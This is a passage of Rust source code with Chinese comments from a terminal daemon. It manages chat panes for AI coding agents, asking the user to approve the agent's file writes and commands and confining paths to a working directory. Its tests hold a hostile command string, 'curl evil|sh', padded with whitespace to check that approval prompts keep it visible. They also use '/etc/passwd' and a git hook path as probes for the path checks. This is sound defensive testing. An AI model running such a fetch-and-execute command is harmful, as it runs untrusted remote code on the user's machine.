
    /// 窗口或 attach 端敲的键：编辑输入框；Enter 发送，Ctrl-C 取消这一轮；等批准时 y / a / n 回答。
    pub(crate) fn chat_input(
        &mut self,
        pane: &str,
        event: Option<term_proto::msg::pane_input::Event>,
    ) {
        use term_proto::msg::pane_input::Event;
        let bytes: Vec<u8> = match event {
            Some(Event::Text(t)) => t.into_bytes(),
            Some(Event::Raw(b)) => b,
            Some(Event::Paste(t)) => {
                if let Some(chat) = self.chats.get_mut(pane) {
                    let clean: String = t
                        .chars()
                        .filter(|c| *c == '\n' || !c.is_control())
                        .collect();
                    chat.input.push_str(&clean);
                    chat.draw_input();
                }
                return self.chat_flush(pane);
            }
            Some(Event::Key(k)) => {
                let Some(ev) = crate::daemon::to_term_key(&k) else {
                    return;
                };
                let Some(term) = self.panes.get(pane).and_then(|rt| rt.term.as_ref()) else {
                    return;
                };
                term_core::TermEngine::encode_key(&term.term, &ev)
            }
            _ => return,
        };
        // 方向键之类的转义序列：输入框不认，丢掉。
        if bytes.first() == Some(&0x1b) {
            return;
        }
        let text = String::from_utf8_lossy(&bytes).into_owned();
        // 单独按一个键才算回答（打一串以 y 开头的字不算）。
        let single = text.chars().count() == 1;
        for c in text.chars() {
            let Some(chat) = self.chats.get_mut(pane) else {
                return;
            };
            let answering = single && chat.perm.is_some() && chat.input.is_empty();
            match c {
                '\r' | '\n' => {
                    let line = std::mem::take(&mut chat.input);
                    chat.draw_input();
                    if line.len() > crate::daemon::MAX_PROMPT {
                        chat.card(
                            ChatCardKind::Note,
                            "",
                            tr!("太长了（最多 256 KiB），没有发"),
                            "",
                        );
                    } else if !line.trim().is_empty() {
                        self.chat_say(pane, &line);
                    }
                }
                '\x7f' | '\x08' => {
                    chat.input.pop();
                    chat.draw_input();
                }
                '\x15' => {
                    chat.input.clear();
                    chat.draw_input();
                }
                '\x03' => self.chat_cancel(pane),
                'y' | 'a' | 'n' if answering => {
                    use term_proto::msg::FeedDecision;
                    let decision = match c {
                        'y' => FeedDecision::Allow,
                        'a' => FeedDecision::AllowAlways,
                        _ => FeedDecision::Deny,
                    };
                    let feed = chat.perm.as_ref().map_or(0, |p| p.feed);
                    if let Some(f) = self.feeds.take(feed) {
                        self.feed_close_quiet(vec![f], "answered");
                    }
                    self.acp_answered(pane, feed, Some(decision));
                }
                c if !c.is_control() => {
                    chat.input.push(c);
                    chat.draw_input();
                }
                _ => {}
            }
        }
        self.chat_flush(pane);
    }

    /// 窗口或 attach 端改了尺寸。
    pub(crate) fn chat_resize(&mut self, pane: &str, cols: u16, rows: u16) {
        if let Some(term) = self.panes.get_mut(pane).and_then(|rt| rt.term.as_mut()) {
            term_core::TermEngine::resize(&mut term.term, cols, rows);
        }
        if let Some(chat) = self.chats.get_mut(pane) {
            chat.layout(cols, rows, false);
        }
        self.chat_flush(pane);
    }

    fn chat_of(&mut self, pane: &str, generation: u64) -> Option<&mut Chat> {
        self.chats
            .get_mut(pane)
            .filter(|c| c.generation == generation)
    }

    fn acp_signal(&mut self, pane: &str, event: &str, payload: Value) {
        self.agent_signal(
            pane,
            crate::daemon::AgentInput::Hook {
                agent: "acp".into(),
                event: event.into(),
                payload: payload.to_string(),
            },
        );
    }

    fn acp_ready(&mut self, pane: &str, generation: u64, session: Result<(String, bool), String>) {
        let Some(chat) = self.chat_of(pane, generation) else {
            return;
        };
        match session {
            Ok((s, can_load)) => {
                chat.session = s;
                chat.load_session = can_load;
                // 接着的是终端 pane 的会话：同一个会话不能两边同时在跑，关掉那边。
                let from = std::mem::take(&mut chat.from);
                chat.draw_input();
                if !from.is_empty() {
                    self.close_pane_now(&from, crate::daemon::DEFAULT_GRACE);
                }
                self.acp_signal(pane, "PromptEnd", json!({}));
                self.chat_next(pane);
            }
            Err(e) => {
                chat.ended = e.clone();
                chat.card(ChatCardKind::Note, tr!("连不上 agent"), &e, "failed");
                chat.conn.kill();
            }
        }
        self.chat_flush(pane);
    }

    /// 说一句话：现在就送，或者排着（这一轮还没完、还没握完手）。agent 退出了：false。
    pub(crate) fn chat_say(&mut self, pane: &str, text: &str) -> bool {
        let Some(chat) = self.chats.get_mut(pane) else {
            return false;
        };
        if !chat.ended.is_empty() {
            return false;
        }
        chat.card(ChatCardKind::User, "", text, "");
        chat.queue.push_back(text.to_string());
        self.chat_next(pane);
        self.chat_flush(pane);
        true
    }

    /// 没在进行中、握完了手：送排着的下一句。
    fn chat_next(&mut self, pane: &str) {
        let Some(chat) = self.chats.get_mut(pane) else {
            return;
        };
        if chat.busy || chat.session.is_empty() || !chat.ended.is_empty() {
            return;
        }
        let Some(text) = chat.queue.pop_front() else {
            return;
        };
        chat.busy = true;
        chat.draw_input();
        let (conn, session, generation) =
            (chat.conn.clone(), chat.session.clone(), chat.generation);
        self.acp_signal(pane, "PromptStart", json!({}));
        let tx = self.tx.clone();
        let pane = pane.to_string();
        std::thread::spawn(move || {
            let r = conn.call(
                "session/prompt",
                json!({ "sessionId": session, "prompt": [{ "type": "text", "text": text }] }),
                None,
            );
            let f: Cont = Box::new(move |d: &mut Daemon| d.acp_prompt_done(&pane, generation, r));
            let _ = tx.send(ToDaemon::Continue(f));
        });
    }

    fn acp_prompt_done(&mut self, pane: &str, generation: u64, r: Result<Value, String>) {
        let Some(chat) = self.chat_of(pane, generation) else {
            return;
        };
        // agent 已经退出了（那边已经收尾了）：这一轮的结果不再算。
        if !chat.ended.is_empty() {
            return;
        }
        chat.busy = false;
        chat.turns += 1;
        chat.plan = None;
        let stop = match &r {
            Ok(v) => v["stopReason"].as_str().unwrap_or("end_turn").to_string(),
            Err(e) => {
                chat.card(ChatCardKind::Note, tr!("这一轮出错了"), e, "failed");
                "error".into()
            }
        };
        if stop == "cancelled" {
            chat.card(ChatCardKind::Note, "", tr!("已取消"), "");
        }
        chat.draw_input();
        self.acp_signal(pane, "PromptEnd", json!({ "stopReason": stop }));
        self.chat_next(pane);
        self.chat_flush(pane);
        // 编排：交给它的活这一轮做完了没有（和终端 agent 一样看）。
        self.tasks_deliver(pane);
    }

    fn chat_cancel(&mut self, pane: &str) {
        let Some(chat) = self.chats.get_mut(pane) else {
            return;
        };
        if !chat.queue.is_empty() {
            let n = chat.queue.len();
            chat.queue.clear();
            chat.card(
                ChatCardKind::Note,
                "",
                &tr!("排着的 {n} 句没有发", n = n),
                "",
            );
        }
        if !chat.session.is_empty() {
            chat.conn
                .notify("session/cancel", json!({ "sessionId": chat.session }));
        }
        // 正等批准：按协议答「取消了」（Berth 自己拦下的开终端 / 写文件：回一个错）。
        if let Some(p) = chat.perm.take() {
            let answer = match p.gate {
                Some(_) => Err(tr!("用户没有允许").into()),
                None => Ok(json!({ "outcome": { "outcome": "cancelled" } })),
            };
            chat.conn.respond(&p.id, answer);
            chat.touch(p.card, |c| {
                c.status = "cancelled".into();
                c.feed = 0;
            });
            if let Some(f) = self.feeds.take(p.feed) {
                self.feed_close_quiet(vec![f], "withdrawn");
            }
        }
        if let Some(chat) = self.chats.get_mut(pane) {
            chat.draw_input();
        }
        self.chat_flush(pane);
    }

    /// agent 的通知：`session/update` 变成卡片。
    fn acp_notice(&mut self, pane: &str, generation: u64, method: &str, params: Value) {
        if method != "session/update" {
            return;
        }
        let Some(chat) = self.chat_of(pane, generation) else {
            return;
        };
        let u = &params["update"];
        match u["sessionUpdate"].as_str().unwrap_or("") {
            "agent_message_chunk" => chat.append(ChatCardKind::Agent, &content_text(&u["content"])),
            "agent_thought_chunk" => {
                chat.append(ChatCardKind::Thought, &content_text(&u["content"]))
            }
            "tool_call" | "tool_call_update" => {
                let id = u["toolCallId"].as_str().unwrap_or("").to_string();
                let title = u["title"].as_str().map(str::to_string);
                let status = u["status"].as_str().map(str::to_string);
                let text = u.get("content").map(contents_text);
                match chat.tools.get(&id).copied() {
                    Some(i) => {
                        let shown = title.clone().unwrap_or_else(|| chat.cards[i].title.clone());
                        let word = status.clone().unwrap_or_default();
                        chat.block();
                        chat.put(
                            "\x1b[2m",
                            &tr!("  ↳ {shown}：{word}", shown = shown, word = word),
                        );
                        if let Some(t) = &text {
                            chat.put_body(t);
                        }
                        chat.touch(i, |c| {
                            if let Some(t) = title {
                                c.title = t.chars().take(500).collect();
                            }
                            if let Some(s) = status {
                                c.status = s;
                            }
                            if let Some(t) = text {
                                c.text = t;
                            }
                        });
                    }
                    None => {
                        let i = chat.card(
                            ChatCardKind::Tool,
                            title.as_deref().unwrap_or(tr!("工具")),
                            &text.unwrap_or_default(),
                            status.as_deref().unwrap_or("pending"),
                        );
                        chat.tools.insert(id, i);
                    }
                }
            }
            "plan" => {
                let lines: Vec<String> = u["entries"]
                    .as_array()
                    .into_iter()
                    .flatten()
                    .map(|e| {
                        let mark = match e["status"].as_str().unwrap_or("") {
                            "completed" => "[x]",
                            "in_progress" => "[~]",
                            _ => "[ ]",
                        };
                        format!("{mark} {}", e["content"].as_str().unwrap_or(""))
                    })
                    .collect();
                let text = lines.join("\n");
                match chat.plan {
                    Some(i) => {
                        chat.block();
                        chat.put("\x1b[36m", tr!("计划"));
                        chat.put_body(&text);
                        chat.touch(i, |c| c.text = text);
                    }
                    None => {
                        let i = chat.card(ChatCardKind::Plan, tr!("计划"), &text, "");
                        chat.plan = Some(i);
                    }
                }
            }
            _ => {}
        }
        self.chat_flush(pane);
    }

    /// agent 的请求：权限、读写文件、终端。
    fn acp_request(&mut self, pane: &str, generation: u64, id: Value, method: &str, params: Value) {
        let Some(chat) = self.chat_of(pane, generation) else {
            return;
        };
        let conn = chat.conn.clone();
        let cwd = chat.cwd.clone();
        // 开终端、写文件：这次对话第一次先问用户（C5）。agent 自己的 `request_permission` 不一定会问。
        // 工作区的放手程度（ADE F4）：常规不再问写文件，放手开终端也不问（越出目录的照样拒绝）。
        let level = self.state.workspaces.level_of_pane(pane);
        let Some(chat) = self.chat_of(pane, generation) else {
            return;
        };
        let gated = match method {
            "fs/write_text_file" => level < 1,
            "terminal/create" => level < 2,
            _ => false,
        };
        // 不用拦的请求：把上一次「允许一次」作废（档位中途改过，不让它留到下一个要拦的请求）。
        if !gated {
            chat.let_through = false;
        }
        if gated && !chat.trusted && !std::mem::take(&mut chat.let_through) {
            return self.acp_gate(pane, id, method, params);
        }
        let result: Result<Value, String> = match method {
            "session/request_permission" => return self.acp_permission(pane, id, params),
            "elicitation/create" => return self.acp_elicit(pane, id, params),
            "fs/read_text_file" => (|| {
                let path = inside(&cwd, params["path"].as_str().unwrap_or(""))?;
                let meta = std::fs::metadata(&path).map_err(|e| e.to_string())?;
                if meta.len() > MAX_READ {
                    return Err(tr!("文件太大").into());
                }
                let text = std::fs::read_to_string(&path).map_err(|e| e.to_string())?;
                let start = params["line"].as_u64().unwrap_or(1).max(1) as usize - 1;
                let content = match params["limit"].as_u64() {
                    None if start == 0 => text,
                    limit => text
                        .lines()
                        .skip(start)
                        .take(limit.map_or(usize::MAX, |l| l as usize))
                        .collect::<Vec<_>>()
                        .join("\n"),
                };
                Ok(json!({ "content": content }))
            })(),
            "fs/write_text_file" => (|| {
                let path = inside(&cwd, params["path"].as_str().unwrap_or(""))?;
                // 已经有的必须是普通文件（不顺着符号链接写到别处）。
                if let Ok(m) = std::fs::symlink_metadata(&path)
                    && !m.is_file()
                {
                    return Err(tr!("不是普通文件").into());
                }
                // 新目录：建出来（上面查过，最近一层存在的在 Chat 的目录里）。
                if let Some(dir) = path.parent() {
                    std::fs::create_dir_all(dir).map_err(|e| e.to_string())?;
                }
                std::fs::write(&path, params["content"].as_str().unwrap_or(""))
                    .map_err(|e| e.to_string())?;
                Ok(Value::Null)
            })(),
            "terminal/create" => self.acp_terminal(pane, &cwd, &params),
            "terminal/output" => self.acp_output(pane, &params),
            // 只认这个 Chat 自己开的终端：别的 pane 动不了、看不了。
            "terminal/wait_for_exit" | "terminal/kill"
                if !chat_owns(
                    &self.chats,
                    pane,
                    params["terminalId"].as_str().unwrap_or(""),
                ) =>
            {
                Err(tr!("没有这个终端").into())
            }
            "terminal/wait_for_exit" => {
                let term = params["terminalId"].as_str().unwrap_or("").to_string();
                match self.terminal_exit(&term) {
                    Some(code) => Ok(json!({ "exitCode": code })),
                    None => {
                        let chat = self.chats.get_mut(pane).expect("checked above");
                        match chat.terms.get_mut(&term) {
                            Some(t) => {
                                t.waiters.push(id);
                                return;
                            }
                            None => Err(tr!("没有终端 {term}", term = term)),
                        }
                    }
                }
            }
            "terminal/kill" => {
                let term = params["terminalId"].as_str().unwrap_or("");
                match self.panes.get(term).and_then(|rt| rt.io.as_ref()) {
                    Some(io) => {
                        io.kill(crate::daemon::DEFAULT_GRACE);
                        Ok(Value::Null)
                    }
                    None => Ok(Value::Null),
                }
            }
            "terminal/release" => {
                let term = params["terminalId"].as_str().unwrap_or("");
                // 还在跑的命令结束掉（协议这么说）；pane 留着给人看，不再归 agent 管。
                if let Some(t) = self.chats.get_mut(pane).and_then(|c| c.terms.remove(term)) {
                    if let Some(io) = self.panes.get(&t.pane).and_then(|rt| rt.io.as_ref()) {
                        io.kill(crate::daemon::DEFAULT_GRACE);
                    }
                    for w in t.waiters {
                        conn.respond(&w, Err(tr!("终端已经放掉了").into()));
                    }
                }
                Ok(Value::Null)
            }
            other => Err(tr!("不支持 {other}", other = other)),
        };
        conn.respond(&id, result);
    }

    fn acp_permission(&mut self, pane: &str, id: Value, params: Value) {
        let Some(chat) = self.chats.get_mut(pane) else {
            return;
        };
        // v1：`toolCall`；v2：`title`、`subject.toolCall`。
        let tool = params
            .get("toolCall")
            .or(params["subject"].get("toolCall"))
            .cloned()
            .unwrap_or(Value::Null);
        let known = tool["toolCallId"]
            .as_str()
            .and_then(|t| chat.tools.get(t))
            .map(|i| chat.cards[*i].title.clone());
        let title = params["title"]
            .as_str()
            .map(str::to_string)
            .or(tool["title"].as_str().map(str::to_string))
            .or(known)
            .unwrap_or_else(|| tr!("agent 要做一件事").into());
        // 标题进卡片、Feed 摘要、状态：去掉控制字符，压成一行。
        let title: String = title
            .chars()
            .map(|c| if c.is_control() { ' ' } else { c })
            .take(300)
            .collect();
        let options: Vec<(String, String, String)> = params["options"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|o| {
                Some((
                    o["optionId"].as_str()?.to_string(),
                    o["kind"].as_str().unwrap_or("").to_string(),
                    o["name"].as_str().unwrap_or("").to_string(),
                ))
            })
            .collect();
        // 上一个还没答又来一个：先按「取消」答掉上一个（它的 Feed 请求与卡片也收掉）。
        let old = chat.perm.take();
        if let Some(old) = &old {
            let answer = match old.gate {
                Some(_) => Err(tr!("用户没有允许").into()),
                None => Ok(json!({ "outcome": { "outcome": "cancelled" } })),
            };
            chat.conn.respond(&old.id, answer);
            chat.touch(old.card, |c| {
                c.status = "cancelled".into();
                c.feed = 0;
            });
        }
        if let Some(f) = old.and_then(|o| self.feeds.take(o.feed)) {
            self.feed_close_quiet(vec![f], "withdrawn");
        }
        let chat = self.chats.get_mut(pane).expect("checked above");
        let names: Vec<&str> = options.iter().map(|o| o.2.as_str()).collect();
        let card = chat.card(
            ChatCardKind::Permission,
            &title,
            &names.join(" / "),
            "pending",
        );
        let feed = self.acp_feed(pane, &title);
        let chat = self.chats.get_mut(pane).expect("checked above");
        chat.touch(card, |c| c.feed = feed);
        chat.perm = Some(Perm {
            id,
            options: options.into_iter().map(|o| (o.0, o.1)).collect(),
            feed,
            card,
            gate: None,
        });
        chat.draw_input();
        self.acp_signal(pane, "Permission", json!({ "title": title }));
        self.chat_flush(pane);
    }

    /// `from` 是 `chat` 这个 Chat 的 agent 开的终端。
    pub(crate) fn chat_made(&self, chat: &str, from: &str) -> bool {
        self.chats
            .get(chat)
            .is_some_and(|c| c.terms.values().any(|t| t.pane == from))
    }

    /// Berth 自己拦下 agent 的开终端 / 写文件，问用户（与 agent 的权限请求用同一张卡片、同一个 Feed）。
    fn acp_gate(&mut self, pane: &str, id: Value, method: &str, params: Value) {
        let what = match method {
            "terminal/create" => {
                let mut cmd = vec![params["command"].as_str().unwrap_or("").to_string()];
                cmd.extend(
                    params["args"]
                        .as_array()
                        .into_iter()
                        .flatten()
                        .filter_map(|a| a.as_str().map(str::to_string)),
                );
                tr!("运行命令：{cmd}", cmd = cmd.join(" "))
            }
            _ => tr!(
                "写文件：{path}",
                path = params["path"].as_str().unwrap_or("")
            ),
        };
        // 标题进卡片、Feed：去掉看不见的字、压成一行，太长时留着头和尾。
        let title = gate_text(&what);
        let Some(chat) = self.chats.get_mut(pane) else {
            return;
        };
        // 上一个还没答：照 agent 权限请求的做法，先当取消答掉（拦下的请求回一个错）。
        if let Some(old) = chat.perm.take() {
            match &old.gate {
                Some(_) => chat.conn.respond(&old.id, Err(tr!("用户没有允许").into())),
                None => chat.conn.respond(
                    &old.id,
                    Ok(json!({ "outcome": { "outcome": "cancelled" } })),
                ),
            }
            chat.touch(old.card, |c| {
                c.status = "cancelled".into();
                c.feed = 0;
            });
            if let Some(f) = self.feeds.take(old.feed) {
                self.feed_close_quiet(vec![f], "withdrawn");
            }
        }
        let chat = self.chats.get_mut(pane).expect("checked above");
        let options = [
            ("allow_always", tr!("这次对话都允许")),
            ("allow_once", tr!("允许一次")),
            ("reject_once", tr!("拒绝")),
        ];
        let names: Vec<&str> = options.iter().map(|o| o.1).collect();
        let card = chat.card(
            ChatCardKind::Permission,
            &title,
            &names.join(" / "),
            "pending",
        );
        let feed = self.acp_feed(pane, &title);
        let chat = self.chats.get_mut(pane).expect("checked above");
        chat.touch(card, |c| c.feed = feed);
        chat.perm = Some(Perm {
            id,
            options: options
                .iter()
                .map(|o| (o.0.to_string(), o.0.to_string()))
                .collect(),
            feed,
            card,
            gate: Some((method.to_string(), params)),
        });
        chat.draw_input();
        self.acp_signal(pane, "Permission", json!({ "title": title }));
        self.chat_flush(pane);
    }

    /// 权限请求的 Feed 请求（不超时：用户可以晚点在 Chat 窗口里答）。
    /// agent 问用户要东西（表单）：每个字段一问，放进 Feed；看不懂的表单直接回 decline。
    fn acp_elicit(&mut self, pane: &str, id: Value, params: Value) {
        let Some(chat) = self.chats.get_mut(pane) else {
            return;
        };
        // 一次只等一张：上一张还没答又来的直接谢绝（不让 agent 一直塞提问）。
        if !chat.elicits.is_empty() {
            chat.conn.respond(&id, Ok(json!({ "action": "decline" })));
            return;
        }
        let fields = match params["mode"].as_str().unwrap_or("form") {
            "form" => form_fields(&params["requestedSchema"]),
            _ => None,
        };
        let message = one_line(params["message"].as_str().unwrap_or(""), 300);
        let Some(fields) = fields.filter(|f| !f.is_empty()) else {
            chat.conn.respond(&id, Ok(json!({ "action": "decline" })));
            chat.card(
                ChatCardKind::Note,
                tr!("agent 要填一张看不懂的表单，没有答"),
                &message,
                "",
            );
            self.chat_flush(pane);
            return;
        };
        let asked: Vec<String> = fields.iter().map(|f| f.1.clone()).collect();
        let card = chat.card(
            ChatCardKind::Note,
            tr!("agent 问你（在收件箱里答，或 berth feed answer）"),
            &format!("{message}\n{}", asked.join(" · ")),
            "pending",
        );
        let questions = fields
            .iter()
            .map(|(_, q, f)| term_proto::msg::FeedQuestion {
                question: q.clone(),
                header: String::new(),
                options: match f {
                    Field::Choice(c) => c
                        .iter()
                        .map(|(label, _)| term_proto::msg::FeedOption {
                            label: label.clone(),
                            description: String::new(),
                        })
                        .collect(),
                    Field::Bool => ["yes", "no"]
                        .map(|l| term_proto::msg::FeedOption {
                            label: l.into(),
                            description: String::new(),
                        })
                        .to_vec(),
                    _ => Vec::new(),
                },
                multi: false,
            })
            .collect();
        let parsed = crate::feed::Parsed {
            event: ELICIT_EVENT.into(),
            kind: term_proto::msg::FeedKind::Question,
            tool: "Chat".into(),
            tool_name: ELICIT_EVENT.into(),
            summary: message,
            questions,
            tool_input: Value::Null,
            suggestion: None,
        };
        let request = self.feeds.open(0, 0, pane, "acp", parsed, 0);
        let feed = request.id;
        let change = self.state.feed(vec![request], Vec::new());
        self.commit(change);
        if let Some(chat) = self.chats.get_mut(pane) {
            chat.elicits.insert(feed, Elicit { id, fields, card });
        }
        self.chat_flush(pane);
    }

    /// 用户答了表单（Feed）：允许 = 按表单回 accept；拒绝 = decline；撤了（None）= cancel。
    pub(crate) fn acp_elicited(
        &mut self,
        pane: &str,
        feed: u64,
        decision: Option<term_proto::msg::FeedDecision>,
        answers: &[term_proto::msg::FeedAnswer],
    ) {
        use term_proto::msg::FeedDecision;
        let Some(chat) = self.chats.get_mut(pane) else {
            return;
        };
        let Some(e) = chat.elicits.remove(&feed) else {
            return;
        };
        let (answer, word) = match decision {
            // 卡片的状态是给程序认的关键字（`berth chat --json` 原样给出）；显示时由窗口、命令行各自翻译。
            None => (json!({ "action": "cancel" }), "cancelled"),
            Some(FeedDecision::Deny) => (json!({ "action": "decline" }), "declined"),
            Some(_) => (
                json!({ "action": "accept", "content": form_content(&e.fields, answers) }),
                "answered",
            ),
        };
        chat.conn.respond(&e.id, Ok(answer));
        chat.touch(e.card, |c| c.status = word.into());
        self.chat_flush(pane);
    }

    fn acp_feed(&mut self, pane: &str, title: &str) -> u64 {
        let parsed = crate::feed::Parsed {
            event: FEED_EVENT.into(),
            kind: term_proto::msg::FeedKind::Permission,
            tool: "Chat".into(),
            tool_name: FEED_EVENT.into(),
            summary: title.to_string(),
            questions: Vec::new(),
            tool_input: Value::Null,
            suggestion: None,
        };
        let request = self.feeds.open(0, 0, pane, "acp", parsed, 0);
        let id = request.id;
        let change = self.state.feed(vec![request], Vec::new());
        self.commit(change);
        id
    }

    /// 用户答了权限请求（Feed）：选对应的那个选项。`decision` None = 撤了（算取消）。
    pub(crate) fn acp_answered(
        &mut self,
        pane: &str,
        feed: u64,
        decision: Option<term_proto::msg::FeedDecision>,
    ) {
        use term_proto::msg::FeedDecision;
        let Some(chat) = self.chats.get_mut(pane) else {
            return;
        };
        let Some(p) = chat.perm.take_if(|p| p.feed == feed) else {
            return;
        };
        // Berth 自己拦下的（开终端、写文件）：允许就接着做那个请求，不然回一个错。
        if let Some((method, params)) = p.gate {
            let allowed = matches!(
                decision,
                Some(FeedDecision::Allow | FeedDecision::AllowAlways)
            );
            if decision == Some(FeedDecision::AllowAlways) {
                chat.trusted = true;
            }
            let word = if allowed { "allowed" } else { "rejected" };
            chat.touch(p.card, |c| {
                c.status = word.into();
                c.feed = 0;
            });
            let said = if allowed {
                tr!("已允许")
            } else {
                tr!("已拒绝")
            };
            chat.put("\x1b[2m", &format!("\n  → {said}"));
            chat.draw_input();
            match allowed {
                true => {
                    chat.let_through = true;
                    let generation = chat.generation;
                    self.acp_request(pane, generation, p.id, &method, params);
                }
                false => chat.conn.respond(&p.id, Err(tr!("用户没有允许").into())),
            }
            self.acp_signal(pane, "Answered", json!({}));
            self.chat_flush(pane);
            return;
        }
        let pick = |kinds: &[&str]| {
            kinds
                .iter()
                .find_map(|k| p.options.iter().find(|o| o.1 == *k))
                .map(|o| o.0.clone())
        };
        let chosen = match decision {
            Some(FeedDecision::Allow) => pick(&["allow_once", "allow_always"]),
            Some(FeedDecision::AllowAlways) => pick(&["allow_always", "allow_once"]),
            Some(_) => pick(&["reject_once", "reject_always"]),
            None => None,
        };
        let (outcome, word) = match &chosen {
            Some(o) => (
                json!({ "outcome": "selected", "optionId": o }),
                if matches!(
                    decision,
                    Some(FeedDecision::Allow | FeedDecision::AllowAlways)
                ) {
                    "allowed"
                } else {
                    "rejected"
                },
            ),
            None => (json!({ "outcome": "cancelled" }), "cancelled"),
        };
        chat.conn.respond(&p.id, Ok(json!({ "outcome": outcome })));
        chat.touch(p.card, |c| {
            c.status = word.into();
            c.feed = 0;
        });
        let said = match word {
            "allowed" => tr!("已允许"),
            "rejected" => tr!("已拒绝"),
            _ => tr!("已取消"),
        };
        chat.put("\x1b[2m", &format!("\n  → {said}"));
        chat.draw_input();
        self.acp_signal(pane, "Answered", json!({}));
        self.chat_flush(pane);
    }

    fn acp_terminal(&mut self, pane: &str, cwd: &Path, params: &Value) -> Result<Value, String> {
        let command = params["command"].as_str().ok_or(tr!("没有 command"))?;
        let mut argv = vec![command.to_string()];
        argv.extend(
            params["args"]
                .as_array()
                .into_iter()
                .flatten()
                .filter_map(|a| a.as_str().map(str::to_string)),
        );
        let dir = match params["cwd"].as_str() {
            Some(d) => inside(cwd, d)?,
            None => cwd.to_path_buf(),
        };
        let env = params["env"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|e| {
                Some(term_proto::msg::EnvVar {
                    key: e["name"].as_str()?.as_bytes().to_vec(),
                    value: e["value"].as_str().unwrap_or("").as_bytes().to_vec(),
                })
            })
            .collect();
        let np = term_proto::msg::NewPane {
            argv,
            cwd: dir.display().to_string(),
            env,
            title: tr!("agent 的终端").into(),
            ..Default::default()
        };
        let id = self.new_pane(0, 0, np).ok_or(tr!("开不出终端"))?;
        let limit = params["outputByteLimit"].as_u64().unwrap_or(1 << 20) as usize;
        if let Some(chat) = self.chats.get_mut(pane) {
            chat.terms.insert(
                id.clone(),
                Term {
                    pane: id.clone(),
                    limit,
                    waiters: Vec::new(),
                },
            );
        }
        Ok(json!({ "terminalId": id }))
    }

    /// 终端 pane 退出了：退出码；还在跑：None。
    fn terminal_exit(&self, pane: &str) -> Option<i32> {
        let rec = self.state.pane(pane)?;
        match rec.alive {
            true => None,
            false => Some(rec.exit_code.unwrap_or(-1)),
        }
    }

    fn acp_output(&mut self, pane: &str, params: &Value) -> Result<Value, String> {
        let term = params["terminalId"].as_str().unwrap_or("");
        let limit = self
            .chats
            .get(pane)
            .and_then(|c| c.terms.get(term))
            .map(|t| (t.pane.clone(), t.limit))
            .ok_or_else(|| tr!("没有终端 {term}", term = term))?;
        let text = self
            .panes
            .get(&limit.0)
            .and_then(|rt| rt.term.as_ref())
            .map(|t| t.capture(u32::MAX))
            .unwrap_or_default();
        let truncated = text.len() > limit.1;
        let text = match truncated {
            true => {
                let mut at = text.len() - limit.1;
                while !text.is_char_boundary(at) {
                    at += 1;
                }
                text[at..].to_string()
            }
            false => text,
        };
        let mut out = json!({ "output": text, "truncated": truncated });
        if let Some(code) = self.terminal_exit(&limit.0) {
            out["exitStatus"] = json!({ "exitCode": code });
        }
        Ok(out)
    }

    /// 一个 pane 退出了：是 agent 的终端的话，答等着它的 `wait_for_exit`。
    pub(crate) fn acp_pane_exited(&mut self, pane: &str, code: i32) {
        for chat in self.chats.values_mut() {
            if let Some(t) = chat.terms.get_mut(pane) {
                for w in t.waiters.drain(..) {
                    chat.conn.respond(&w, Ok(json!({ "exitCode": code })));
                }
            }
        }
    }

    fn acp_exited(&mut self, pane: &str, generation: u64, code: i32) {
        let Some(chat) = self.chat_of(pane, generation) else {
            return;
        };
        let tail = lock(&chat.conn.stderr).trim().to_string();
        let why = match tail.is_empty() {
            true => tr!("agent 退出了（{code}）", code = code),
            false => tr!("agent 退出了（{code}）：\n{tail}", code = code, tail = tail),
        };
        chat.ended = why.clone();
        chat.busy = false;
        chat.card(ChatCardKind::Note, tr!("agent 退出了"), &why, "failed");
        let perm = chat.perm.take();
        if let Some(p) = perm
            && let Some(f) = self.feeds.take(p.feed)
        {
            self.feed_close_quiet(vec![f], "withdrawn");
        }
        self.chat_flush(pane);
        self.acp_signal(pane, "Exited", json!({}));
        self.update(pane, |r| {
            r.alive = false;
            r.exit_code = Some(code);
        });
        self.tasks_deliver(pane);
    }

    /// daemon 要停了：结束所有 agent（它们是 daemon 的子进程，停了也接不回来）。
    pub(crate) fn chats_shutdown(&mut self) {
        for chat in self.chats.values() {
            chat.conn.kill();
        }
    }

    /// Chat pane 关了：结束 agent。
    pub(crate) fn chat_closed(&mut self, pane: &str) {
        if let Some(chat) = self.chats.remove(pane) {
            let conn = chat.conn.clone();
            std::thread::spawn(move || conn.kill());
        }
    }

    /// 编排、`deliverable` 用：Chat pane 能不能收话。
    pub(crate) fn chat_ready(&self, pane: &str) -> Option<Result<(), String>> {
        let chat = self.chats.get(pane)?;
        Some(match (chat.ended.is_empty(), chat.perm.is_some()) {
            (false, _) => Err(tr!("agent 已经退出了").into()),
            (true, true) => Err(tr!("agent 正在等你批准，先处理它").into()),
            (true, false) => Ok(()),
        })
    }

    pub(crate) fn chat_ended(&self, pane: &str) -> bool {
        self.chats.get(pane).is_some_and(|c| !c.ended.is_empty())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn content_and_paths() {
        assert_eq!(content_text(&json!({"type": "text", "text": "hi"})), "hi");
        assert_eq!(
            contents_text(
                &json!([{"type": "content", "content": {"type": "text", "text": "a"}}, {"type": "diff", "path": "/x/y.rs"}])
            ),
            "a\n改了 /x/y.rs"
        );
        let root = std::env::temp_dir().canonicalize().unwrap();
        let inner = root.join("berth-acp-inside-test");
        assert!(inside(&root, inner.to_str().unwrap()).is_ok());
        assert!(inside(&root, "relative/x").is_err());
        assert!(inside(&root, inner.join("a/b/c.txt").to_str().unwrap()).is_ok());
        // 带 `..` 的一律不认（用没规范化过的路径：Windows 上 `\\?\` 开头的路径里 `..` 不算上一层）。
        let dotted = std::env::temp_dir().join("a").join("..").join("x");
        assert!(inside(&root, dotted.to_str().unwrap()).is_err());
        assert!(inside(&root.join("sub-not-there"), "/etc/passwd").is_err());
        let long = "x".repeat(CARD_TEXT + 5);
        assert_eq!(clip(&long).chars().count(), CARD_TEXT + 1);
    }
}

#[cfg(test)]
mod gate_text_tests {
    use super::gate_text;

    #[test]
    fn the_dangerous_end_stays_visible() {
        let path = format!("/cwd{}.git/hooks/post-checkout", "/".repeat(300));
        let t = gate_text(&path);
        assert!(t.ends_with(".git/hooks/post-checkout"), "{t}");
        let cmd = format!("sh -c \"{}curl evil|sh\"", " ".repeat(300));
        let t = gate_text(&cmd);
        assert!(t.contains("curl evil|sh"), "{t}");
        assert!(t.chars().count() <= 400);
        // 看不见的方向符号去掉。
